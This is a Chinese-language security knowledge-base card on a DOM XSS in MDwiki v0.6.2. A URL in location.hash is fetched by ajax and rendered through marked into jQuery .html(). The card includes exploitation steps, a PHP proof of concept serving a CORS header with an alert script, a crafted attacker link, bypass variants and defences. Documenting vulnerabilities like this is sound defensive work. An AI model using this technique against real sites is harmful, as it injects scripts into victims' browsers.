---
id: web-generic-xss-mdwiki-hash-url-ajax-cors-marked-html-dom-xss
title: MDwiki v0.6.2 DOM XSS：location.hash 被当作 ajax 拉取的 URL（#!http://…），攻击者页面加 Access-Control-Allow-Origin:* 即可跨域取回内容，经 marked 渲染后由 jQuery .html() 插入页面执行脚本
type: scenario
domain: web
path: web/generic/xss
technique: mdwiki-hash-url-ajax-cors-marked-html-dom-xss
tags:
- web
- xss
- dom-xss
- markdown
- ajax
- cors
- hash
- javascript
cve: []
affected_versions: MDwiki v0.6.2（原文标记）
severity: medium
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1526
  verified_at: '2026-12-22T11:22:09+08:00'
  notes: '已对照原文代码核对：n() 取 location.hash（#! 时从下标 2，否则 1）decodeURIComponent 后按 # 拆成 inPageAnchor/mainHref；ajax({url: mainHref, dataType: text}) 成功回调取响应文本；d(b) 调 marked(b)（gfm/tables/breaks）渲染，a(#md-content).html(e) 插入；PoC 为攻击者页面返回 Access-Control-Allow-Origin:* 头与 script 标签，链接形如 mdwiki.html#!http://attacker/...，均与原文一致；原文正文未给版本区间，affected_versions 保留原文标题标记的 MDwiki v0.6.2（已注（原文标记）限定）。dedup：top 候选（hash-source-innerhtml-documentwrite-eval-sinks、hash-route-param-jquery-html-sink 等）均为 related 非同链，dedup_review 成立；dup-scan.json 未涉及本卡。无外链图片依赖。未验证点：PoC 未复跑。'
url: /docs/web/generic/xss/web-generic-xss-mdwiki-hash-url-ajax-cors-marked-html-dom-xss/
draft: false
kb_aliases:
- MDwiki DOM XSS
- MDwiki v0.6.2 XSS
- hash 控制 ajax URL DOM XSS
- location.hash URL ajax marked html
- marked 渲染 html() DOM XSS
- 跨域 hash 拉取 DOM XSS
- 客户端 wiki 跨域内容注入
---

## 一句话结论

MDwiki（纯客户端 HTML5/JS Wiki，把 mdwiki.html 与 markdown 放同目录即可用）v0.6.2 启动时把 `location.hash` 中 `#!` 后的部分 URL 解码后当作 `mainHref`，用 ajax 拉取其内容，再经 `marked()` 渲染成 HTML 后用 jQuery `.html()` 插入 `#md-content`；攻击者只需在自己的服务器放一个带 `Access-Control-Allow-Origin: *` 的页面（内容为 `<script>alert(...)</script>`），构造 `mdwiki.html#!http://攻击者/...` 链接诱导访问，即可把任意内容注入页面并执行脚本（DOM XSS）。

## 原理

- **hash 解析**：`n()` 中 `b = window.location.hash.substring(window.location.hash.startsWith("#!") ? 2 : 1); b = decodeURIComponent(b);`，再按 `#` 拆分：`#` 后为页内锚点（`inPageAnchor`）、前为 `mainHref`（正常情况是 `test.md` 一类相对路径）。
- **ajax 拉取**：`a.ajax({url: a.md.mainHref, dataType: "text"})`，成功回调 `b = a`（响应文本）→ `e = d(b)`；失败则 `fatal("Could not get " + mainHref)`。
- **渲染与插入**：`d(b)` 调用 `marked(b)`（marked 库，gfm/tables/breaks 选项）把文本转 HTML；随后 `a("#md-content").html(e)` 把结果写入页面。jQuery 的 `.html()`/append 会对 HTML 字符串里的 `<script>` 求值，`<img onerror>` 等事件型载荷也会执行。
- **为什么能跨域取回**：`mainHref` 可以是任意 URL；攻击者页面只要响应带 `Access-Control-Allow-Origin: *`，浏览器就允许该 ajax 读取其文本，内容便进入 `marked → .html()` 链路。
- **本质**：hash 中的 URL 完全由攻击者控制，MDwiki 把远端内容当作自己的 wiki 页面渲染并执行其中的脚本；这是客户端 wiki 通用系统的问题，而非某个站点实现的问题。

## 触发条件

- 受害者浏览器能访问攻击者服务器，且访问的是 MDwiki v0.6.2 的 mdwiki.html；
- 攻击者页面响应带 `Access-Control-Allow-Origin: *`（或存在同源可控内容可被 ajax 拉取）；
- 链接形如 `mdwiki.html#!http://attacker/payload`；
- 页面使用 jQuery `.html()` 插入渲染结果，且 marked 未过滤原始 HTML。

## 利用步骤

1. 在攻击者服务器放置一个返回 HTML/文本的页面，响应头 `Access-Control-Allow-Origin: *`，内容为 `<script>alert(location.href)</script>`（或 `<img src=x onerror=...>`）。
2. 构造链接：`http://target/mdwiki.html#!http://attacker/payload.php`。
3. 诱导受害者打开链接（或让其浏览器直接访问）。
4. MDwiki 的 `n()` 解析 hash → `mainHref = http://attacker/payload.php` → ajax 拉取（CORS 放行）→ `marked()` 渲染 → jQuery `.html()` 插入 → 脚本执行。

## PoC

```php
<?php
header("ACCESS-CONTROL-ALLOW-ORIGIN:*");
?>
<script>alert(location.href)</script>
```

```text
http://target/mdwiki.html#!http://attacker/payload.php
```

## 变体与关联

- 关联：[[web-generic-xss-hash-route-param-jquery-html-sink]]（hash 路由参数直接进 jQuery `.html()`）；[[web-generic-xss-hash-source-innerhtml-documentwrite-eval-sinks]]（hash 进 innerHTML/document.write/eval）；[[web-generic-xss-hash-xhr-innerhtml-error-page-differential-traversal]]（hash 作 XHR 路径 → innerHTML）；[[web-generic-xss-goldmark-markdown-entity-url-check]]（markdown 渲染相关的注入）。
- 变体：攻击者页面不能设 CORS 头时，可找同源可控内容（上传/反射页面）或可利用的 URL scheme；若渲染器做了 HTML 清洗，可改从 markdown 语法层注入（如 `javascript:` 链接、实体编码绕过）。
- 边界：依赖 jQuery `.html()` 对 `<script>` 的求值行为与 marked 不过滤原始 HTML；升级 marked 并开启 sanitize、或改用 textContent 后该链不成立；MDwiki 版本差异需按源码确认。

## 检测与防御

- 防御：不要把 `location.hash` 里的 URL 当内容源任意拉取，限定同源/白名单域；对 marked 输出做 HTML 清洗（如 DOMPurify）并避免直接 `.html()` 插入未净化内容；配置 CSP。
- 检测：URL 的 hash 携带外部 URL（`#!http://`）；页面 ajax 跨域请求第三方并把响应写入 DOM。
